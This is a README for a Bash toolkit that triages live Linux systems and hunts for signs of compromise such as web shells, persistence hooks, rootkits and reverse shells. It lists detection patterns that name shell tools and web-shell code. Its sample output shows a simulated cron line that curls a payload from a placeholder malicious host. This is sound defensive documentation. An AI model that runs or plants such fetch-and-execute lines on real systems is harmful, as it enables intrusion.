# Reaper

> **Agentless Linux Live-Response Triage & Post-Exploitation Threat Hunting Toolkit**

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Shell: Bash](https://img.shields.io/badge/Shell-Bash%204%2B-green.svg)](https://www.gnu.org/software/bash/)
[![Platform: Linux](https://img.shields.io/badge/Platform-Linux-blue.svg)](https://kernel.org)
[![Category: Blue Team / DFIR](https://img.shields.io/badge/Category-Blue%20Team%20%7C%20DFIR-red.svg)](#)

**Reaper** is a lightweight, agentless Linux live-response and threat-hunting toolkit written in pure Bash. Designed for incident responders, SOC analysts, and system administrators, Reaper automates forensic artifact extraction and anomaly detection across running processes, network sockets, persistence hooks, and system configurations—without installing external daemons or heavy runtime dependencies.

---

## Threat Model & Operational Scope

In production security operations, no single tool fits all scenarios. Reaper is purpose-built for scenarios where deploying a commercial EDR agent is impractical, forbidden, or too late:

**Good fit**
- Emergency incident response triage
- Air-gapped or unmonitored Linux servers
- Finding commodity malware and cryptominers
- CCDC and CTF defense
- Baseline audits for small VPS and homelab hosts
- Quick checks before full forensic imaging

**Not designed for**
- Continuous kernel event streaming (use eBPF tools or auditd)
- Memory dump acquisition (use LiME and Volatility)
- Detecting kernel-mode rootkits that hook system calls

### Detection Strengths vs. Known Limitations

| Capability | How Reaper Detects It | Real-World Tradeoff & Limitations |
| :--- | :--- | :--- |
| **Unlinked In-Memory Binaries** | Queries `/proc/[0-9]*/exe` via `readlink` looking for ` (deleted)` tags. | Highly effective against commodity droppers that delete themselves from `/tmp`. May flag legitimate long-running daemons after package updates before service restart. |
| **Web Shells & RCE Spawns** | Scans `ps -ef` for shell/interpreter binaries (`bash`, `nc`, `python`) spawned under web-server UIDs (`www-data`, `nginx`, `apache`). | Rapidly flags unauthorized web compromise; does not detect in-process module-based execution that avoids spawning subshells. |
| **Persistence Mechanisms** | Recursively audits `/etc/cron*`, `/var/spool/cron`, systemd service unit `ExecStart` directives, and system-wide shell profiles (`/etc/profile`, `/etc/bash.bashrc`, `/etc/profile.d/`). | Detects standard cron/service hooks; each user's own `.bashrc` and `.profile`, custom timer units or unconventional file triggers require manual analyst inspection. |
| **Userland Rootkits & Tampering** | Audits `/etc/ld.so.preload` and verifies core system package checksums via `dpkg -V` or `rpm -Va`. | Detects shared-library injection and modified system binaries (`ps`, `ls`, `login`); cannot detect kernel-space (Ring 0) rootkits hiding from userspace. |
| **Network Sockets & Reverse Shells** | Queries `ss` / `netstat` for sockets bound to common offensive ports and flags active connections tied to shell processes. | Catches common reverse shells, but ordinary services on ports such as 8080 and legitimate Python or Perl services can also be flagged; adversaries tunneling C2 over port 443 (HTTPS) or DNS require deep packet inspection / proxy telemetry. |

---

## Module Architecture

Reaper executes a modular telemetry collection pipeline:

| Module | Script File | Target Artifacts & Detection Logic |
| :--- | :--- | :--- |
| **System Info Baseline** | `modules/system_info.sh` | Host identity, kernel version, uptime, user accounts, extra UID 0 accounts, and blank passwords. |
| **Process & Memory Analysis** | `modules/process_analysis.sh` | In-memory deleted executables (`/proc/*/exe`), web-user shell parentage, CPU miner anomalies (`>50%`), and masqueraded process names (`.` or space prefixes). |
| **Network Forensics** | `modules/network_forensics.sh` | Active/listening TCP/UDP sockets, shell-bound network connections, promiscuous interfaces (sniffers), and static `/etc/hosts` redirects. |
| **Authentication Audit** | `modules/auth_analysis.sh` | SSH authentication logs, sudoers passwordless rules (`NOPASSWD`), and `.ssh/authorized_keys` permission integrity across all users. |
| **Persistence Detection** | `modules/persistence_detection.sh` | All user and system crontabs, user-defined systemd service units, and global `/etc/profile.d/` shell execution hooks. |
| **Filesystem Hunting** | `modules/filesystem_hunt.sh` | World-writable directories, SUID/SGID binaries, hidden or executable files in temporary directories, and recent executable modifications. |
| **Malware & Web Shells** | `modules/malware_ioc.sh` | Web-root regex signatures (`eval(base64_decode`, `system($_GET`), known web shell filenames, and encoded base64 process execution. |
| **Privilege Escalation Audit** | `modules/privesc_analysis.sh` | Linux file capabilities (`getcap`), SUID GTFObins audit, Docker/LXD group memberships, and NFS `no_root_squash` mounts. |
| **Rootkit & Kernel Check** | `modules/rootkit_check.sh` | `/etc/ld.so.preload` inspection, `/proc/modules` known rootkit signatures (Diamorphine, Reptile), and package manager binary verification (`dpkg -V` / `rpm -Va`). |
| **IOC Hunting Engine** | `modules/ioc_hunt.sh` | Computes SHA-256 hashes of running binaries against `iocs/malicious_hashes.txt` and cross-references active connections against `iocs/malicious_ips.txt`. |
| **Live Monitor Console** | `modules/live_monitor.sh` | Real-time console tracking of CPU load, memory utilization, listening socket counts, and tailed authentication log events. |

---

## Repository Directory Structure

```
Reaper/
├── reaper.sh                 # Master CLI orchestrator & interactive dashboard
├── install.sh                # Environment dependency verification helper
├── LICENSE                   # MIT License
├── README.md                 # Technical documentation & operational guide
├── baseline/                 # Host baseline snapshot files
├── reports/                  # Timestamped plain-text and structured JSON scan outputs
├── logs/                     # Execution audit logs
├── iocs/                     # Threat intelligence indicator blacklists
│   ├── malicious_hashes.txt  # SHA-256 process hashes (not included, add your own)
│   └── malicious_ips.txt     # C2 IP addresses (empty by default)
├── tools/                    # Support utilities & automation scripts
│   ├── generate_baseline.sh  # Baseline state snapshot generator
│   ├── quick_triage.sh       # Fast SIEM-friendly CLI triage utility
│   └── demo_test.sh          # Benign anomaly generator for validation
├── tests/                    # Automated tests
└── modules/                  # Modular hunting engines
    ├── system_info.sh
    ├── process_analysis.sh
    ├── network_forensics.sh
    ├── auth_analysis.sh
    ├── persistence_detection.sh
    ├── filesystem_hunt.sh
    ├── malware_ioc.sh
    ├── privesc_analysis.sh
    ├── rootkit_check.sh
    ├── live_monitor.sh
    └── ioc_hunt.sh
```

---

## Usage Guide

### Prerequisites
Reaper requires a standard Linux distribution with Bash 4.0+ and root privileges (`sudo`):
```bash
sudo ./install.sh
```

### 1. Interactive Console Mode
Launches the terminal menu to execute individual modules or targeted sweeps:
```bash
sudo ./reaper.sh
```

### 2. Headless Full Sweep (Ideal for Cron or Automated Scans)
Executes all detection modules non-interactively and writes reports to `reports/`:
```bash
sudo ./reaper.sh --all
```

### 3. Fast SIEM Triage Mode
Executes a rapid, lightweight triage check that prints timestamped lines a SIEM can ingest. It covers only extra UID 0 accounts, deleted binaries in memory, common reverse shell ports and `/etc/ld.so.preload`:
```bash
sudo ./reaper.sh --triage
```

---

## Anomaly Simulation & Detection Verification

Reaper includes a benign threat simulator (`demo_test.sh`) to safely generate observable artifacts (benign `/tmp` executables, cron entries, mock base64 parameters) and verify detector response:

```bash
# 1. Spin up temporary benign anomalies
sudo ./tools/demo_test.sh --start

# 2. Run a full scan to see the findings (quick triage does not cover these)
sudo ./reaper.sh --all

# 3. Clean up all temporary modifications cleanly
sudo ./tools/demo_test.sh --cleanup
```

---

## Sample Output

Quick triage on a clean Ubuntu 24.04 system:

```
[2026-12-22T22:03:29Z] [INFO] [TRIAGE_START] Starting quick threat triage scan...
[2026-12-22T22:03:29Z] [OK] [ACCOUNTS] Only root has UID 0 privileges
[2026-12-22T22:03:29Z] [OK] [MEMORY] No deleted running process binaries in memory
[2026-12-22T22:03:29Z] [OK] [NETWORK] No active connections on common reverse shell ports
[2026-12-22T22:03:29Z] [OK] [PERSISTENCE] No system library injection preload hooks active
[2026-12-22T22:03:29Z] [INFO] [TRIAGE_END] Quick triage scan completed.
```

Lines from a full scan with the simulator running:

```
  [!] [HIGH] Suspicious crontab entry detected in /var/spool/cron/crontabs/root (Matches pattern: wget\|curl):
    -> * * * * * # Reaper Demo - curl http://malicious-site.com/payload.sh
  [!] [HIGH] Suspicious file(s) found in /tmp (hidden or executable):
    -> -rwxr-xr-x 1 root root 35336 Dec 22 22:04 /tmp/reaper_sleep_demo
  [!] [HIGH] Potential base64-encoded shell execution in progress:
    ->      18 root     bash -c trap "kill \$!; exit" TERM; sleep 3600 & wait echo c2hlbGw= | base64 -d
```

Expect false alarms. Some findings are settings that may be intended, such as passwordless sudo rules, members of the `docker` group or recently updated system binaries, so review each one before acting on it.

---

## Tests

The tests need Linux, Bash and Python 3, and no extra packages:
```bash
python3 -m unittest discover -s tests
```

---

## License

Distributed under the MIT License. See [LICENSE](LICENSE) for details.
